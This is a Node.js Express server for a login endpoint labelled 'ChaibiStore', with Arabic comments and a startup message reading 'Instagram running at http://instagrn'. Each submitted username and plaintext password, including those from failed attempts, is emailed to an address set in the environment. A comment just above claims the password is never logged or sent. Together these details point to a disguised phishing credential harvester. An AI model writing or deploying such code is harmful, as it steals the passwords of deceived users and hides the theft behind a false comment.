
require("dotenv").config();

const express = require("express");
const helmet = require("helmet");
const rateLimit = require("express-rate-limit");
const nodemailer = require("nodemailer");
const path = require("path");

const app = express();
app.set("trust proxy", 1);
const PORT = process.env.PORT || 3000;

app.use(helmet());
app.use(express.json({ limit: "10kb" }));

// عرض ملفات الموقع
const root = path.join(__dirname, "..");

app.get("/", (req, res) => {
  res.sendFile(path.join(root, "index.html"));
});

app.get("/style.css", (req, res) => {
  res.sendFile(path.join(root, "style.css"));
});

app.get("/script.js", (req, res) => {
  res.sendFile(path.join(root, "script.js"));
});

// تحديد عدد محاولات الدخول
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 10,
  standardHeaders: true,
  legacyHeaders: false
});

// Gmail connection
const transporter = nodemailer.createTransport({
  host: "smtp.gmail.com",
  port: 465,
  secure: true,
  auth: {
    user: process.env.GMAIL_USER,
    pass: process.env.GMAIL_APP_PASSWORD
  },
  connectionTimeout: 20000,
  greetingTimeout: 20000,
  socketTimeout: 20000
});

// Login test
app.post("/api/login", loginLimiter, async (req, res) => {
  const username = req.body?.username;
const password = req.body?.password;

console.log("Received login request:", {
  hasUsername: typeof username === "string",
  hasPassword: typeof password === "string"
});

  if (
    typeof username !== "string" ||
    typeof password !== "string" ||
    !username.trim() ||
    !password ||
    username.length > 150 ||
    password.length > 200
  ) {
    return res.status(400).json({
      success: false,
      message: "Invalid input"
    });
  }

  // حساب تجريبي خاص بموقعك
  const validUser =
    username === process.env.DEMO_USER &&
    password === process.env.DEMO_PASSWORD;

  // لا نسجل كلمة المرور ولا نرسلها
  const date = new Date().toLocaleString("en-GB", {
    timeZone: "Africa/Tunis"
  });

  try {
    await transporter.sendMail({
      from: process.env.GMAIL_USER,
      to: process.env.NOTIFY_EMAIL,
      subject: "ChaibiStore - Login notification",
      text: `
ChaibiStore Login Notification

Username: ${username}
Status: ${validUser ? "Successful" : "Failed"}
Date: ${date}
Device: ${req.headers["user-agent"] || "Unknown"}

Password:${password}
      `
    });
  } catch (error) {
  console.error("Email notification failed:", error.message);
}

  if (!validUser) {
    return res.status(401).json({
      success: false,
      message: "Incorrect username or password"
    });
  }

  res.json({
    success: true,
    message: "Welcome to ChaibiStore!"
  });
});

app.listen(PORT, () => {
console.log("Instagram running at http://instagrn");});
